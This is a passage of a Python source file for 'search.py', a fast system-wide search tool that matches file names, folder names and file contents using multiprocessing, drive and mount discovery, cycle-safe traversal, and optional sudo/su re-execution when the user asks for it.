                        return FileScanResult(path=path, line_matches=line_matches)
                finally:
                    mm.close()
                if utf16_enc_mmap is not None:
                    os.lseek(fd, 0, os.SEEK_SET)
                    line_matches = _scan_utf16_stream(
                        fd, utf16_enc_mmap, matcher, max_matches=opts.max_matches_per_file
                    )
                    return FileScanResult(path=path, line_matches=line_matches)
            except (OSError, ValueError, BufferError):
                # Fallback to streaming read if mmap fails (e.g. concurrent truncate)
                os.lseek(fd, 0, os.SEEK_SET)

        # Huge file (> 128 MiB) or mmap fallback: streaming chunks
        probe = os.read(fd, BINARY_PROBE_BYTES)
        if not probe:
            return FileScanResult(path=path, line_matches=[])
        os.lseek(fd, 0, os.SEEK_SET)

        utf16_enc = detect_utf16_bom(probe[:4])
        if utf16_enc is not None:
            line_matches = _scan_utf16_stream(
                fd, utf16_enc, matcher, max_matches=opts.max_matches_per_file
            )
            return FileScanResult(path=path, line_matches=line_matches)

        if is_probably_binary(probe):
            if not (opts.include_binary or explicit_file):
                return FileScanResult(path=path, line_matches=[])
            if matcher.str_regex is None:
                bin_hit = _scan_binary_stream(fd, matcher)
                return FileScanResult(path=path, line_matches=[], binary_match=bin_hit)

        line_matches = _scan_streaming(fd, matcher, max_matches=opts.max_matches_per_file)
        return FileScanResult(path=path, line_matches=line_matches)

    except PermissionError:
        return FileScanResult(path=path, line_matches=[], permission_denied=True)
    except OSError as exc:
        if exc.errno in (errno.EACCES, errno.EPERM):
            return FileScanResult(path=path, line_matches=[], permission_denied=True)
        if exc.errno in (errno.ENOENT, errno.ELOOP, errno.ENXIO, errno.ENODEV):
            return FileScanResult(path=path, line_matches=[])
        return FileScanResult(path=path, line_matches=[], error=exc.strerror or str(exc))
    finally:
        if fd != -1:
            try:
                os.close(fd)
            except OSError:
                pass


# ---------------------------------------------------------------------------
# Multiprocessing Worker Setup
# ---------------------------------------------------------------------------

_WORKER_MATCHER: PatternMatcher | None = None
_WORKER_OPTS: SearchOptions | None = None


def _init_worker(matcher: PatternMatcher, opts: SearchOptions) -> None:
    global _WORKER_MATCHER, _WORKER_OPTS
    _WORKER_MATCHER = matcher
    _WORKER_OPTS = opts


def _worker_scan_batch(batch: list[tuple[str, bool]]) -> list[FileScanResult]:
    assert _WORKER_MATCHER is not None and _WORKER_OPTS is not None
    matcher = _WORKER_MATCHER
    opts = _WORKER_OPTS
    out: list[FileScanResult] = []
    for path, explicit_file in batch:
        res = scan_single_file(path, matcher, opts, explicit_file=explicit_file)
        if res.line_matches or res.binary_match or res.permission_denied or res.error:
            out.append(res)
    return out


# ---------------------------------------------------------------------------
# System Drive / Mount Discovery & Iterative Cycle-Free Directory Traversal
# ---------------------------------------------------------------------------

def is_privileged() -> bool:
    """Return True if running as root (POSIX) or Administrator (Windows)."""
    if os.name == "nt":
        try:
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        except Exception:
            return False
    geteuid = getattr(os, "geteuid", None)
    return bool(geteuid is not None and geteuid() == 0)


def configure_console() -> None:
    """Enable UTF-8 output and VT100 ANSI escape processing on Windows 10/11."""
    if os.name == "nt":
        for stream in (sys.stdout, sys.stderr):
            reconf = getattr(stream, "reconfigure", None)
            if reconf is not None:
                try:
                    reconf(encoding="utf-8", errors="replace")
                except Exception:
                    pass
        try:
            kernel32 = ctypes.windll.kernel32
            handle = kernel32.GetStdHandle(-11)  # STD_OUTPUT_HANDLE
            mode = ctypes.c_uint32()
            if kernel32.GetConsoleMode(handle, ctypes.byref(mode)):
                kernel32.SetConsoleMode(handle, mode.value | 0x0004)  # ENABLE_VIRTUAL_TERMINAL_PROCESSING
        except Exception:
            pass


def get_system_roots() -> list[str]:
    """Return root paths covering the entire OS and all mounted drives."""
    if os.name == "nt":
        roots: list[str] = []
        try:
            kernel32 = ctypes.windll.kernel32
            # Suppress 'There is no disk in the drive' dialogs on empty removable drives
            kernel32.SetErrorMode(0x0001)  # SEM_FAILCRITICALERRORS
            mask = kernel32.GetLogicalDrives()
            for idx in range(26):
                if mask & (1 << idx):
                    drive = f"{chr(ord('A') + idx)}:\\"
                    if os.path.exists(drive):
                        roots.append(drive)
        except Exception:
            for code in range(ord("A"), ord("Z") + 1):
                drive = f"{chr(code)}:\\"
                if os.path.exists(drive):
                    roots.append(drive)
        return roots or ["C:\\"]

    # On POSIX (Linux / macOS / Android / iOS), '/' covers the root filesystem and
    # every mounted SSD/HDD/partition (/mnt, /media, /run/media, /Volumes, /storage).
    # If '/' itself is unreadable (e.g. chmod 0711 on non-rooted Android/containers),
    # also seed accessible storage & home roots so user/storage files are still searched.
    roots = ["/"]
    if not os.access("/", os.R_OK):
        candidates = [
            "/storage/emulated/0",
            "/storage",
            "/sdcard",
            "/mnt",
            "/media",
            "/Volumes",
            os.path.expanduser("~"),
        ]
        for cand in candidates:
            if cand and cand != "/" and os.path.isdir(cand) and os.access(cand, os.R_OK):
                roots.append(cand)
    return roots


def _unescape_proc_mount(path: str) -> str:
    return (
        path.replace("\\040", " ")
        .replace("\\011", "\t")
        .replace("\\012", "\n")
        .replace("\\134", "\\")
    )


def get_virtual_mount_points() -> set[str]:
    """Read /proc/mounts (Linux/Android) to identify pseudo-filesystem mount points."""
    if os.name == "nt":
        return set()
    vpoints = set(VIRTUAL_ROOT_DIRS)
    try:
        with open("/proc/mounts", "r", encoding="utf-8", errors="replace") as f:
            for line in f:
                parts = line.split()
                if len(parts) >= 3:
                    mnt = os.path.normpath(_unescape_proc_mount(parts[1]))
                    fstype = parts[2]
                    if fstype in VIRTUAL_FS_TYPES:
                        vpoints.add(mnt)
    except OSError:
        pass
    return vpoints


def _make_inode_key(
    st: os.stat_result,
    path: str,
    follow_symlinks: bool,
) -> tuple[int, int] | tuple[str, str]:
    """
    Build a unique identity key for cycle/duplicate detection.
    Falls back to normalized path on filesystems where st_ino == 0
    (e.g. Windows FAT32/exFAT, Android FUSE /sdcard, some network mounts).
    """
    if st.st_ino:
        return (st.st_dev, st.st_ino)
    norm = os.path.realpath(path) if follow_symlinks else os.path.abspath(path)
    return ("path", os.path.normcase(norm))


def _is_windows_junction(entry: os.DirEntry[str]) -> bool:
    """Detect Windows directory junctions when not following symlinks."""
    if os.name != "nt":
        return False
    is_junc = getattr(entry, "is_junction", None)
    if is_junc is not None:
        try:
            return bool(is_junc())
        except OSError:
            return False
    return False


class SearchStats:
    __slots__ = (
        "dirs_scanned",
        "files_scanned",
        "dir_matches",
        "file_name_matches",
        "files_with_content_matches",
        "line_matches",
        "binary_matches",
        "skipped_permission",
        "restricted_samples",
        "errors",
    )

    def __init__(self) -> None:
        self.dirs_scanned = 0
        self.files_scanned = 0
        self.dir_matches = 0
        self.file_name_matches = 0
        self.files_with_content_matches = 0
        self.line_matches = 0
        self.binary_matches = 0
        self.skipped_permission = 0
        self.restricted_samples: list[str] = []
        self.errors = 0

    def record_restricted(self, path: str) -> None:
        self.skipped_permission += 1
        if len(self.restricted_samples) < 5:
            self.restricted_samples.append(path)

    @property
    def total_matches(self) -> int:
        return (
            self.dir_matches
            + self.file_name_matches
            + self.line_matches
            + self.binary_matches
        )


def _format_queries(qs: Sequence[str]) -> str:
    return ", ".join(f'"{q}"' for q in qs)


def emit_scan_result(
    res: FileScanResult,
    stats: SearchStats,
    pal: Palette,
    out_write,
) -> None:
    if res.permission_denied:
        stats.record_restricted(res.path)
        return
    if res.error:
        stats.errors += 1
        return

    had_content_match = False

    if res.binary_match is not None:
        bm = res.binary_match
        stats.binary_matches += 1
        had_content_match = True
        out_write(
            f"{pal.MAGENTA}[BIN]{pal.RESET}  {pal.CYAN}{res.path}{pal.RESET} "
            f"{pal.DIM}(offset: {bm.offset}, matched: {_format_queries(bm.queries)}){pal.RESET}\n"
        )

    for lm in res.line_matches:
        stats.line_matches += 1
        had_content_match = True
        out_write(
            f"{pal.GREEN}[LINE]{pal.RESET} {pal.CYAN}{res.path}{pal.RESET}"
            f"{pal.YELLOW}:{lm.line_no}{pal.RESET} "
            f"{pal.DIM}({_format_queries(lm.queries)}){pal.RESET} | {lm.snippet}\n"
        )

    if had_content_match:
        stats.files_with_content_matches += 1


def _scan_batch_inline(
    batch: list[tuple[str, bool]],
    matcher: PatternMatcher,
    opts: SearchOptions,
) -> list[FileScanResult]:
    out: list[FileScanResult] = []
    for path, explicit_file in batch:
        res = scan_single_file(path, matcher, opts, explicit_file=explicit_file)
        if res.line_matches or res.binary_match or res.permission_denied or res.error:
            out.append(res)
    return out


def run_search(
    queries: Sequence[str],
    targets: Sequence[str],
    opts: SearchOptions,
    system_mode: bool = False,
    quiet: bool = False,
    use_color: bool = True,
    out_write=None,
    err_write=None,
    should_stop=None,
) -> int:
    t_start = time.perf_counter()
    # Integration hooks: default to search.py's own stdout/stderr when the
    # caller does not supply writers, so the engine behaves exactly as the
    # standalone script does.
    out_write = sys.stdout.write if out_write is None else out_write
    err_write = sys.stderr.write if err_write is None else err_write
    pal = Palette(use_color)
    matcher = PatternMatcher(queries, ignore_case=opts.ignore_case, exact_space=opts.exact_space)
    if not matcher.queries:
        err_write("Error: No non-empty search patterns provided.\n")
        return 2

    stats = SearchStats()
    io_lock = threading.Lock()

    # Deduplication by (st_dev, st_ino) (with normalized-path fallback when st_ino == 0) prevents:
    #   1) Infinite loops on symlink/junction/bind-mount cycles
    #   2) Duplicate work on overlapping targets or hardlinks
    seen_dirs: set[tuple[int, int] | tuple[str, str]] = set()
    seen_files: set[tuple[int, int] | tuple[str, str]] = set()

    skip_mounts = get_virtual_mount_points() if (system_mode and not opts.include_virtual) else set()

    dir_queue: deque[tuple[str, int]] = deque()  # (dir_path, st_dev)
    pending_files: deque[tuple[str, bool, int]] = deque()  # (path, explicit_file, approx_size)

    # Resolve initial targets
    expanded_targets: list[str] = []
    for tgt in targets:
        low = tgt.strip().lower()
        if low in ("system", "all"):
            system_mode = True
            skip_mounts = get_virtual_mount_points() if not opts.include_virtual else set()
            expanded_targets.extend(get_system_roots())
        else:
            expanded_targets.append(tgt)

    if not expanded_targets:
        expanded_targets = ["."]

    fast_posix_inode = os.name == "posix" and not opts.follow_symlinks

    for raw_target in expanded_targets:
        abs_target = os.path.abspath(os.path.expanduser(raw_target))
        if os.name == "posix" and abs_target.startswith("//"):
            abs_target = "/" + abs_target.lstrip("/")
        try:
            st = os.stat(abs_target) if opts.follow_symlinks else os.lstat(abs_target)
        except PermissionError:
            stats.record_restricted(abs_target)
            continue
        except OSError as exc:
            err_write(f"Warning: cannot access target '{raw_target}': {exc.strerror or exc}\n")
            stats.errors += 1
            continue

        base_name = os.path.basename(abs_target.rstrip(os.sep)) or abs_target
        matched_qs = matcher.match_name(base_name)

        if stat.S_ISDIR(st.st_mode):
            key = _make_inode_key(st, abs_target, opts.follow_symlinks)
            if key not in seen_dirs:
                seen_dirs.add(key)
                if matched_qs:
                    stats.dir_matches += 1
                    out_write(
                        f"{pal.YELLOW}[DIR]{pal.RESET}  {pal.BOLD}{abs_target}{pal.RESET} "
                        f"{pal.DIM}(matched: {_format_queries(matched_qs)}){pal.RESET}\n"
                    )
                dir_queue.append((abs_target, st.st_dev))
        elif stat.S_ISREG(st.st_mode):
            key = _make_inode_key(st, abs_target, opts.follow_symlinks)
            if key not in seen_files:
                seen_files.add(key)
                if matched_qs:
                    stats.file_name_matches += 1
                    out_write(
                        f"{pal.CYAN}[FILE]{pal.RESET} {pal.BOLD}{abs_target}{pal.RESET} "
                        f"{pal.DIM}(matched: {_format_queries(matched_qs)}){pal.RESET}\n"
                    )
                pending_files.append((abs_target, True, st.st_size))
        elif stat.S_ISLNK(st.st_mode):
            if matched_qs:
                stats.file_name_matches += 1
                out_write(
                    f"{pal.CYAN}[LINK]{pal.RESET} {pal.BOLD}{abs_target}{pal.RESET} "
                    f"{pal.DIM}(matched: {_format_queries(matched_qs)}){pal.RESET}\n"
                )
        else:
            if matched_qs:
                stats.file_name_matches += 1
                out_write(
                    f"{pal.CYAN}[NODE]{pal.RESET} {pal.BOLD}{abs_target}{pal.RESET} "
                    f"{pal.DIM}(matched: {_format_queries(matched_qs)}){pal.RESET}\n"
                )

    # Iterative directory discovery using os.scandir() (no recursion limit!)
    def iter_discovered_files() -> Iterator[tuple[str, bool, int]]:
        while pending_files:
            if should_stop is not None and should_stop():
                return
            yield pending_files.popleft()

        while dir_queue:
            if should_stop is not None and should_stop():
                return
            cur_dir, cur_dev = dir_queue.popleft()
            if cur_dir in skip_mounts:
                continue
            with io_lock:
                stats.dirs_scanned += 1
            try:
                with os.scandir(cur_dir) as it:
                    for entry in it:
                        name = entry.name
                        if not opts.include_hidden and name.startswith("."):
                            continue

                        full_path = entry.path
                        try:
                            if not opts.follow_symlinks and _is_windows_junction(entry):
                                is_dir = False
                                is_file = False
                            else:
                                is_dir = entry.is_dir(follow_symlinks=opts.follow_symlinks)
                                is_file = False if is_dir else entry.is_file(follow_symlinks=opts.follow_symlinks)
                        except PermissionError:
                            with io_lock:
                                stats.record_restricted(full_path)
                            continue
                        except OSError as exc:
                            if exc.errno in (errno.EACCES, errno.EPERM):
                                with io_lock:
                                    stats.record_restricted(full_path)
                            continue

                        matched_qs = matcher.match_name(name)

                        if is_dir:
                            if full_path in skip_mounts:
                                continue
                            try:
                                dst = entry.stat(follow_symlinks=opts.follow_symlinks)
                            except PermissionError:
                                with io_lock:
                                    stats.record_restricted(full_path)
                                continue
                            except OSError:
                                continue

                            dkey = _make_inode_key(dst, full_path, opts.follow_symlinks)
                            if dkey in seen_dirs:
                                continue
                            seen_dirs.add(dkey)

                            if matched_qs:
                                with io_lock:
                                    stats.dir_matches += 1
                                    out_write(
                                        f"{pal.YELLOW}[DIR]{pal.RESET}  {pal.BOLD}{full_path}{pal.RESET} "
                                        f"{pal.DIM}(matched: {_format_queries(matched_qs)}){pal.RESET}\n"
                                    )
                            dir_queue.append((full_path, dst.st_dev))

                        elif is_file:
                            if matched_qs:
                                with io_lock:
                                    stats.file_name_matches += 1
                                    out_write(
                                        f"{pal.CYAN}[FILE]{pal.RESET} {pal.BOLD}{full_path}{pal.RESET} "
                                        f"{pal.DIM}(matched: {_format_queries(matched_qs)}){pal.RESET}\n"
                                    )
                            if fast_posix_inode:
                                try:
                                    ino = entry.inode()
                                except OSError:
                                    ino = 0
                                if ino:
                                    fkey: tuple[int, int] | tuple[str, str] = (cur_dev, ino)
                                else:
                                    fkey = ("path", full_path)
                                if fkey in seen_files:
                                    continue
                                seen_files.add(fkey)
                                yield (full_path, False, 4096)
                            else:
                                try:
                                    fst = entry.stat(follow_symlinks=opts.follow_symlinks)
                                    fkey = _make_inode_key(fst, full_path, opts.follow_symlinks)
                                    if fkey in seen_files:
                                        continue
                                    seen_files.add(fkey)
                                    yield (full_path, False, fst.st_size)
                                except PermissionError:
                                    with io_lock:
                                        stats.record_restricted(full_path)
                                except OSError:
                                    continue
                        else:
                            # Symlink / Windows junction (when not following), FIFO, socket, or device:
                            # check name only, never open content!
                            if matched_qs:
                                with io_lock:
                                    stats.file_name_matches += 1
                                    out_write(
                                        f"{pal.CYAN}[ENTRY]{pal.RESET} {pal.BOLD}{full_path}{pal.RESET} "
                                        f"{pal.DIM}(matched: {_format_queries(matched_qs)}){pal.RESET}\n"
                                    )

            except PermissionError:
                with io_lock:
                    stats.record_restricted(cur_dir)
            except OSError:
                with io_lock:
                    stats.errors += 1

    # Adaptive execution:
    # Buffer initial files first. Small searches finish in-process with zero pool overhead.
    use_fork = sys.platform.startswith("linux") and "fork" in mp.get_all_start_methods()
    min_files = MIN_MULTIPROC_FILES if use_fork else MIN_SPAWN_FILES
    min_bytes = MIN_MULTIPROC_BYTES if use_fork else MIN_SPAWN_BYTES

    file_iter = iter_discovered_files()
    initial_batch: list[tuple[str, bool, int]] = []
    initial_bytes = 0
    exhausted = False

    for item in file_iter:
        initial_batch.append(item)
        initial_bytes += item[2]
        if len(initial_batch) >= min_files or initial_bytes >= min_bytes:
            break
    else:
        exhausted = True

    cpu_count = os.cpu_count() or 4
    workers = opts.threads_or_procs if opts.threads_or_procs > 0 else min(cpu_count, 16)

    if exhausted or workers <= 1:
        for path, explicit_file, _ in initial_batch:
            if should_stop is not None and should_stop():
                return 130
            stats.files_scanned += 1
            res = scan_single_file(path, matcher, opts, explicit_file=explicit_file)
            emit_scan_result(res, stats, pal, out_write)
    else:
        # Build batches lazily so directory traversal overlaps with parallel workers
        def batch_generator() -> Iterator[list[tuple[str, bool]]]:
            cur_batch: list[tuple[str, bool]] = []
            cur_bytes = 0

            for path, explicit_file, sz in initial_batch:
                if should_stop is not None and should_stop():
                    return
                with io_lock:
                    stats.files_scanned += 1
                cur_batch.append((path, explicit_file))
                cur_bytes += sz
                if len(cur_batch) >= WORKER_BATCH_FILES or cur_bytes >= WORKER_BATCH_BYTES:
                    yield cur_batch
                    cur_batch = []
                    cur_bytes = 0

            for path, explicit_file, sz in file_iter:
                if should_stop is not None and should_stop():
                    return
                with io_lock:
                    stats.files_scanned += 1
                cur_batch.append((path, explicit_file))
                cur_bytes += sz
                if len(cur_batch) >= WORKER_BATCH_FILES or cur_bytes >= WORKER_BATCH_BYTES:
                    yield cur_batch
                    cur_batch = []
                    cur_bytes = 0

            if cur_batch:
                yield cur_batch

        start_method = "fork" if use_fork else "spawn"
        pool = None
        try:
            ctx = mp.get_context(start_method)
            pool = ctx.Pool(processes=workers, initializer=_init_worker, initargs=(matcher, opts))
        except (OSError, PermissionError, ImportError, RuntimeError):
            pool = None

        if pool is not None:
            with pool:
                for batch_results in pool.imap_unordered(_worker_scan_batch, batch_generator(), chunksize=1):
                    for res in batch_results:
                        with io_lock:
                            emit_scan_result(res, stats, pal, out_write)
        else:
            # Fallback for Android/iOS/sandboxed environments where POSIX SemLock (/dev/shm) is restricted
            with ThreadPoolExecutor(max_workers=workers) as tpool:
                for batch_results in tpool.map(lambda b: _scan_batch_inline(b, matcher, opts), batch_generator()):
                    for res in batch_results:
                        with io_lock:
                            emit_scan_result(res, stats, pal, out_write)

    if should_stop is not None and should_stop():
        return 130

    elapsed = time.perf_counter() - t_start

    if not quiet:
        out_write(
            f"\n{pal.DIM}--- Done in {elapsed:.3f}s | "
            f"Scanned: {stats.dirs_scanned:,} dirs, {stats.files_scanned:,} files | "
            f"Matched: {stats.dir_matches:,} folder names, {stats.file_name_matches:,} file names, "
            f"{stats.line_matches:,} lines across {stats.files_with_content_matches:,} file(s)"
            + (f", {stats.binary_matches:,} binary" if stats.binary_matches else "")
            + f" | Skipped restricted: {stats.skipped_permission:,} ---{pal.RESET}\n"
        )
        if stats.skipped_permission > 0 and not is_privileged():
            if os.name == "nt":
                out_write(
                    f"{pal.YELLOW}Notice: As this is not an Administrative PowerShell or CMD in Windows, "
                    f"I am not able to search in {stats.skipped_permission:,} restricted folder(s)/file(s).{pal.RESET}\n"
                )
            else:
                out_write(
                    f"{pal.YELLOW}Notice: As you are not root (and did not use 'sudo' or 'python search.py root'), "
                    f"I am not able to search in {stats.skipped_permission:,} restricted folder(s)/file(s).{pal.RESET}\n"
                )
            if stats.restricted_samples:
                more = f" (+{stats.skipped_permission - len(stats.restricted_samples):,} more)" if stats.skipped_permission > len(stats.restricted_samples) else ""
                out_write(
                    f"{pal.DIM}  Restricted path(s){more}: "
                    + ", ".join(stats.restricted_samples)
                    + f"{pal.RESET}\n"
                )
    sys.stdout.flush()
    return 0 if stats.total_matches > 0 else 1


# ---------------------------------------------------------------------------
# CLI Parsing (supports `>target`, `> target`, `> restricted folder`, flags)
# ---------------------------------------------------------------------------

def _resolve_target_tokens(tokens: list[str]) -> list[str]:
    """
    Resolve tokens collected after a standalone `>`:
      - e.g. ['system'] -> ['system']
      - e.g. ['  system  '] -> ['system']
      - e.g. ['restricted', 'folder'] -> ['restricted folder'] if it exists or looks like one name
    """
    if not tokens:
        return []
    if len(tokens) == 1:
        t = tokens[0]
        if os.path.lexists(t):
            return [t]
        stripped = t.strip()
        return [stripped] if stripped else []
    joined = " ".join(tokens).strip()
    if joined.lower() in ("system", "all") or os.path.lexists(joined):
        return [joined]
    cleaned_tokens = [tok if os.path.lexists(tok) else tok.strip() for tok in tokens]
    cleaned_tokens = [tok for tok in cleaned_tokens if tok]
    if any(os.path.lexists(tok) for tok in cleaned_tokens):
        return cleaned_tokens
    return [joined] if joined else []


def parse_cli_args(
    argv: Sequence[str],
    allow_root_keyword: bool = True,
) -> tuple[argparse.Namespace, list[str], list[str], bool, list[str]]:
    parser = argparse.ArgumentParser(
        prog="search.py",
        add_help=True,
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description=(
            "Super-fast system-wide multi-pattern search (files, folders, and contents).\n\n"
            "IMPORTANT FOR BASH/ZSH USERS:\n"
            "  In bash/zsh, an unquoted '>' redirects stdout and overwrites that file!\n"
            "  Always quote '>' targets or use -t/--in or interactive mode:\n"
            '    python search.py "1223" ">read.txt"\n'
            '    python search.py "2423" "hello world" ">Folder" ">mama.txt"\n'
            '    python search.py "anything" "> system"\n'
            '    python search.py "1223" -t read.txt\n'
            "    python search.py   (interactive mode: unquoted >read.txt works directly!)"
        ),
    )
    parser.add_argument("-i", "--ignore-case", action="store_true", help="Case-insensitive search")
    parser.add_argument("-W", "--exact-space", action="store_true", help="Preserve leading/trailing whitespace in queries")
    parser.add_argument("-L", "--follow-symlinks", action="store_true", help="Follow directory/file symlinks (cycle-safe)")
    parser.add_argument("-a", "--binary", action="store_true", help="Search inside binary files too")
    parser.add_argument("--no-hidden", action="store_true", help="Skip hidden dotfiles/directories")
    parser.add_argument("--virtual", action="store_true", help="Include /proc, /sys, /dev during > system")
    parser.add_argument("-t", "--in", dest="in_targets", action="append", default=[], help="Shell-safe target path (or system/all)")
    parser.add_argument("-j", "--jobs", type=int, default=0, help="Worker process count (0 = auto)")
    parser.add_argument("-m", "--max-matches", type=int, default=0, help="Max line matches per file (0 = unlimited)")
    parser.add_argument("--max-size", type=int, default=0, help="Skip files larger than N bytes (0 = unlimited)")
    parser.add_argument("-q", "--quiet", action="store_true", help="Suppress summary footer")
    parser.add_argument("--no-color", action="store_true", help="Disable ANSI colors")
    parser.add_argument("-I", "--interactive", action="store_true", help="Launch interactive search prompt")

    # Separate known flags from positional queries and `>` target specs cleanly
    known_no_val = {
        "-h", "--help", "-i", "--ignore-case", "-W", "--exact-space",
        "-L", "--follow-symlinks", "-a", "--binary", "--no-hidden",
        "--virtual", "-q", "--quiet", "--no-color", "-I", "--interactive",
    }
    known_with_val = {"-t", "--in", "-j", "--jobs", "-m", "--max-matches", "--max-size"}

    flag_args: list[str] = []
    positional: list[str] = []
    idx = 0
    end_of_flags = False
    double_dash_pos: int | None = None

    while idx < len(argv):
        arg = argv[idx]
        if not end_of_flags:
            if arg == "--":
                end_of_flags = True
                double_dash_pos = len(positional)
                idx += 1
                continue
            if arg in known_no_val:
                flag_args.append(arg)
                idx += 1
                continue
            if arg in known_with_val:
                flag_args.append(arg)
                if idx + 1 < len(argv):
                    flag_args.append(argv[idx + 1])
                    idx += 2
                else:
                    idx += 1
                continue
            if any(arg.startswith(opt + "=") for opt in ("-t", "--in", "-j", "--jobs", "-m", "--max-matches", "--max-size")):
                flag_args.append(arg)
                idx += 1
                continue

        positional.append(arg)
        idx += 1

    ns = parser.parse_args(flag_args)

    # Detect leading `root` keyword (e.g. `search.py root "query" >Folder`)
    # Only treat `root` as privilege-escalation keyword if at least one query token
    # follows it (before any `>` target begins) and `--` didn't precede it.
    want_root = False
    remaining_pos = positional
    if (
        allow_root_keyword
        and double_dash_pos != 0
        and positional
        and positional[0] == "root"
        and len(positional) >= 2
        and not positional[1].startswith(">")
    ):
        want_root = True
        remaining_pos = positional[1:]

    # Rebuild forwarded args without `root` for safe re-execution under sudo/su/doas
    if double_dash_pos is not None:
        shift = 1 if want_root else 0
        adj_dd = max(0, double_dash_pos - shift)
        forwarded_argv: list[str] = [
            *flag_args,
            *remaining_pos[:adj_dd],
            "--",
            *remaining_pos[adj_dd:],
        ]
    else:
        forwarded_argv = [*flag_args, *remaining_pos]

    queries: list[str] = []
    targets: list[str] = list(ns.in_targets)

    # Parse queries and `>` targets from positional args
    pos_idx = 0
    while pos_idx < len(remaining_pos):
        tok = remaining_pos[pos_idx]
        if tok.startswith(">"):
            raw_rest = tok[1:]
            rest = raw_rest if (raw_rest and os.path.lexists(raw_rest)) else raw_rest.strip()
            pos_idx += 1
            collected: list[str] = [rest] if rest else []
            while pos_idx < len(remaining_pos) and not remaining_pos[pos_idx].startswith(">"):
                collected.append(remaining_pos[pos_idx])
                pos_idx += 1
            targets.extend(_resolve_target_tokens(collected))
        else:
            if tok == "":
                print("Warning: ignoring empty query string \"\".", file=sys.stderr)
            else:
                queries.append(tok)
            pos_idx += 1

    return ns, queries, targets, want_root, forwarded_argv


def run_with_root_elevation(forwarded_argv: Sequence[str]) -> int | None:
    """
    Re-run search.py with elevated root privileges (asking for password in terminal)
    on Linux, macOS, Android, and iOS.
    On Windows, or when already root, returns None so execution continues normally.
    """
    if os.name == "nt" or is_privileged():
        return None

    script_path = os.path.abspath(__file__)
    py_exe = sys.executable or shutil.which("python3") or "python3"
    cmd_tail = [py_exe, script_path, *forwarded_argv]

    for tool in ("sudo", "doas", "tsu"):
        exe = shutil.which(tool)
        if exe:
            proc = subprocess.run([exe, *cmd_tail])
            return proc.returncode

    su_exe = shutil.which("su")
    if su_exe:
        joined_cmd = shlex.join(cmd_tail)
        proc = subprocess.run([su_exe, "-c", joined_cmd])
        return proc.returncode

    print(
        "Warning: 'root' requested, but no elevation tool (sudo, doas, tsu, su) was found. "
        "Continuing with current user permissions.",
        file=sys.stderr,
    )
    return None


def tokenize_interactive_line(line: str) -> list[str]:
    """
    Tokenize an interactive search line supporting:
      - single ('...') and double ("...") quotes
      - literal-quote searches via doubled quotes: ""omarchy"" -> '"omarchy"'
      - >target, > target, >"New Folder", and unquoted > New Folder >New Foldere 2
      - Windows backslash preservation (os.name == "nt")
    """
    tokens: list[str] = []
    n = len(line)
    i = 0
    allow_escape = os.name != "nt"

    while i < n:
        while i < n and line[i].isspace():
            i += 1
        if i >= n:
            break

        # Support doubled-quote literal wrapping at token start:
        # e.g. ""omarchy"" -> '"omarchy"', ""py"" -> '"py"', ''omarchy'' -> "'omarchy'"
        if line[i:i + 2] in ('""', "''"):
            q2 = line[i:i + 2]
            end = line.find(q2, i + 2)
            if (
                end != -1
                and (end + 2 == n or line[end + 2].isspace())
                and line[i + 2:end].strip() != ""
            ):
                q1 = q2[0]
                tokens.append(f"{q1}{line[i + 2:end]}{q1}")
                i = end + 2
                continue

        buf: list[str] = []
        while i < n and not line[i].isspace():
            ch = line[i]
            if ch in ('"', "'"):
                quote = ch
                i += 1
                while i < n and line[i] != quote:
                    if allow_escape and quote == '"' and line[i] == "\\" and i + 1 < n:
                        nxt = line[i + 1]
                        if nxt in ('"', "\\"):
                            buf.append(nxt)
                            i += 2
                            continue
                    buf.append(line[i])
                    i += 1
                if i >= n:
                    raise ValueError("No closing quotation")
                i += 1  # consume closing quote
            elif allow_escape and ch == "\\" and i + 1 < n:
                buf.append(line[i + 1])
                i += 2
            else:
                buf.append(ch)
                i += 1

        tokens.append("".join(buf))

    return tokens


def interactive_repl() -> int:
    print(
        'Interactive search.py mode (type "exit" or Ctrl+D to quit)\n'
        'Example: "2423" "hello world" >Folder >mama.txt > system\n'
        'Literal quotes example: ""omarchy"" >All-Projects  or  \'"omarchy"\' >All-Projects\n'
        'Root example: root "hello boss" > restricted folder\n'
    )
    while True:
        try:
            line = input("search> ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return 0
        if not line:
            continue
        if line.lower() in ("exit", "quit", ":q"):
            return 0
        try:
            argv = tokenize_interactive_line(line)
            first_is_quoted = line.lstrip().startswith(('"', "'"))
            ns, queries, targets, want_root, forwarded_argv = parse_cli_args(
                argv, allow_root_keyword=not first_is_quoted
            )
        except ValueError as exc:
            print(f"Parse error: {exc}", file=sys.stderr)
            continue
        except SystemExit:
            continue

        if not queries:
            print('Please provide at least one quoted search query, e.g. "hello" >Folder')
            continue

        if want_root:
            rc = run_with_root_elevation(forwarded_argv)
            if rc is not None:
                continue

        opts = SearchOptions(
            ignore_case=ns.ignore_case,
            exact_space=ns.exact_space,
            follow_symlinks=ns.follow_symlinks,
            include_binary=ns.binary,
            include_hidden=not ns.no_hidden,
            include_virtual=ns.virtual,
            max_file_size=max(0, ns.max_size),
            max_matches_per_file=max(0, ns.max_matches),
            threads_or_procs=max(0, ns.jobs),
        )
        use_color = sys.stdout.isatty() and not ns.no_color
        run_search(queries, targets, opts, quiet=ns.quiet, use_color=use_color)


def search_main(argv: Sequence[str] | None = None) -> int:
    configure_console()
    raw_argv = list(sys.argv[1:] if argv is None else argv)

    if not raw_argv:
        if sys.stdin.isatty():
            return interactive_repl()
        print('Usage: python search.py "query" ">target"  (run with --help for details)', file=sys.stderr)
        return 2

    ns, queries, targets, want_root, forwarded_argv = parse_cli_args(raw_argv)

    if ns.interactive:
        return interactive_repl()

    if not queries:
        print('Error: No search queries provided. Example: python search.py "1223" ">read.txt"', file=sys.stderr)
        return 2

    if want_root:
        rc = run_with_root_elevation(forwarded_argv)
        if rc is not None:
            return rc

    # Helpful diagnostic if stdout appears redirected by bash and no targets were seen
    if not targets and not sys.stdout.isatty():
        print(
            'Note: No ">target" argument was received; searching current directory. '
            'In bash/zsh, quote targets like ">read.txt" so the shell does not intercept ">".',
            file=sys.stderr,
        )

    opts = SearchOptions(
        ignore_case=ns.ignore_case,
        exact_space=ns.exact_space,
        follow_symlinks=ns.follow_symlinks,
        include_binary=ns.binary,
        include_hidden=not ns.no_hidden,
        include_virtual=ns.virtual,
        max_file_size=max(0, ns.max_size),
        max_matches_per_file=max(0, ns.max_matches),
        threads_or_procs=max(0, ns.jobs),
    )
